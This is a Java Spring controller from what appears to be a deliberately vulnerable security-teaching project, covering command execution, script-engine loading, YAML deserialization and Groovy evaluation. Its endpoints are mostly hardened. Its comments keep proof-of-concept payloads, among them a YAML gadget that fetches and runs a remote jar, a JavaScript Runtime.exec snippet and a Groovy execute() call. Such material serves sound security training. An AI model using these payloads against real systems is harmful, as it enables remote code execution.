package org.joychou.controller;

import groovy.lang.GroovyShell;
import lombok.extern.slf4j.Slf4j;
import org.codehaus.groovy.ast.expr.BinaryExpression;
import org.codehaus.groovy.ast.expr.ConstantExpression;
import org.codehaus.groovy.ast.expr.Expression;
import org.codehaus.groovy.ast.expr.UnaryMinusExpression;
import org.codehaus.groovy.ast.expr.UnaryPlusExpression;
import org.codehaus.groovy.ast.stmt.BlockStatement;
import org.codehaus.groovy.ast.stmt.ExpressionStatement;
import org.codehaus.groovy.ast.stmt.ReturnStatement;
import org.codehaus.groovy.ast.stmt.Statement;
import org.codehaus.groovy.control.CompilationFailedException;
import org.codehaus.groovy.control.CompilerConfiguration;
import org.codehaus.groovy.control.customizers.SecureASTCustomizer;
import org.codehaus.groovy.syntax.Types;
import org.joychou.security.SecurityUtil;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RestController;
import org.springframework.web.util.HtmlUtils;
import org.yaml.snakeyaml.Yaml;
import org.yaml.snakeyaml.constructor.SafeConstructor;

import javax.script.Bindings;
import javax.script.ScriptContext;
import javax.script.ScriptEngine;
import javax.script.ScriptEngineManager;
import java.io.BufferedInputStream;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.util.Arrays;
import java.util.List;


/**
 * Java code execute
 *
 * @author JoyChou @ 2018-05-24
 */
@Slf4j
@RestController
@RequestMapping("/rce")
public class Rce {

    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        StringBuilder sb = new StringBuilder();

        // No shell, allowlisted executable, strictly filtered arguments.
        String[] argv = SecurityUtil.safeCommand(cmd);
        if (argv == null) {
            return "Bad boy. I got u.";
        }

        try {
            Process p = new ProcessBuilder(argv).start();
            BufferedInputStream in = new BufferedInputStream(p.getInputStream());
            BufferedReader inBr = new BufferedReader(new InputStreamReader(in));
            String tmpStr;

            while ((tmpStr = inBr.readLine()) != null) {
                sb.append(tmpStr);
            }

            if (p.waitFor() != 0) {
                if (p.exitValue() == 1)
                    return "Command exec failed!!";
            }

            inBr.close();
            in.close();
        } catch (Exception e) {
            return HtmlUtils.htmlEscape(e.toString());
        }
        // Command output is not trusted as HTML: encode before echoing it back.
        return HtmlUtils.htmlEscape(sb.toString());
    }


    /**
     * <a href="http://localhost:8080/rce/ProcessBuilder?cmd=whoami">POC</a>
     */
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        // No shell, allowlisted executable, strictly filtered arguments.
        String[] arrCmd = SecurityUtil.safeCommand(cmd);
        if (arrCmd == null) {
            return "Bad boy. I got u.";
        }

        try {
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
            BufferedInputStream in = new BufferedInputStream(p.getInputStream());
            BufferedReader inBr = new BufferedReader(new InputStreamReader(in));
            String tmpStr;

            while ((tmpStr = inBr.readLine()) != null) {
                sb.append(tmpStr);
            }
        } catch (Exception e) {
            return e.toString();
        }

        return sb.toString();
    }


    /**
     * http://localhost:8080/rce/jscmd?jsurl=http://xx.yy/zz.js
     *
     * curl http://xx.yy/zz.js
     * var a = mainOutput(); function mainOutput() { var x=java.lang.Runtime.getRuntime().exec("open -a Calculator");}
     *
     * @param jsurl js url
     */
    @GetMapping("/jscmd")
    public String jsEngine(String jsurl) throws Exception{
        // Only load scripts from allowlisted http(s) domains.
        if (SecurityUtil.checkURL(jsurl) == null) {
            return "Bad boy. I got u.";
        }
        // js nashorn javascript ecmascript
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        if (engine == null) {
            return "No script engine available";
        }
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        // Pass the url as data instead of concatenating it into script source.
        bindings.put("jsurl", jsurl);
        engine.eval("load(jsurl)", bindings);
        return "ok";
    }


    /**
     * http://localhost:8080/rce/vuln/yarm?content=!!javax.script.ScriptEngineManager%20[!!java.net.URLClassLoader%20[[!!java.net.URL%20[%22http://test.joychou.org:8086/yaml-payload.jar%22]]]]
     * yaml-payload.jar: https://github.com/artsploit/yaml-payload
     *
     * @param content payloads
     */
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        // SafeConstructor only builds standard YAML types (maps, lists, scalars); arbitrary
        // class instantiation via global tags such as !!javax.script.ScriptEngineManager is rejected.
        Yaml y = new Yaml(new SafeConstructor());
        y.load(content);
    }

    @GetMapping("/sec/yarm")
    public void secYarm(String content) {
        Yaml y = new Yaml(new SafeConstructor());
        y.load(content);
    }

    /**
     * http://localhost:8080/rce/groovy?content="open -a Calculator".execute()
     * @param content groovy shell
     */
    @GetMapping("groovy")
    public String groovyshell(String content) {
        try {
            return String.valueOf(evalGroovyExpression(content));
        } catch (IllegalArgumentException e) {
            return "Bad boy. I got u.";
        }
    }

    private static final List<Integer> GROOVY_ALLOWED_TOKENS = Arrays.asList(
            Types.PLUS, Types.MINUS, Types.MULTIPLY, Types.DIVIDE, Types.MOD);

    /**
     * Evaluate a Groovy expression in a sandbox that only accepts constants and
     * arithmetic operators. Method calls, property access, imports, closures, and
     * class definitions are rejected at compile time.
     *
     * @param content groovy expression
     * @return evaluation result
     * @throws IllegalArgumentException if the script is null or uses anything outside the allowlist
     */
    static Object evalGroovyExpression(String content) {
        if (content == null) {
            throw new IllegalArgumentException("empty script");
        }
        SecureASTCustomizer secure = new SecureASTCustomizer();
        secure.setMethodDefinitionAllowed(false);
        secure.setClosuresAllowed(false);
        secure.setPackageAllowed(false);
        secure.setImportsWhitelist(Arrays.<String>asList());
        secure.setStarImportsWhitelist(Arrays.<String>asList());
        secure.setStaticImportsWhitelist(Arrays.<String>asList());
        secure.setStaticStarImportsWhitelist(Arrays.<String>asList());
        secure.setStatementsWhitelist(Arrays.<Class<? extends Statement>>asList(
                BlockStatement.class, ExpressionStatement.class, ReturnStatement.class));
        secure.setExpressionsWhitelist(Arrays.<Class<? extends Expression>>asList(
                ConstantExpression.class, BinaryExpression.class,
                UnaryMinusExpression.class, UnaryPlusExpression.class));
        secure.setTokensWhitelist(GROOVY_ALLOWED_TOKENS);

        CompilerConfiguration config = new CompilerConfiguration();
        config.addCompilationCustomizers(secure);
        try {
            return new GroovyShell(config).evaluate(content);
        } catch (CompilationFailedException | SecurityException e) {
            throw new IllegalArgumentException("script not allowed", e);
        }
    }



    public static void main(String[] args) throws Exception{
        Runtime.getRuntime().exec("touch /tmp/x");
    }
}

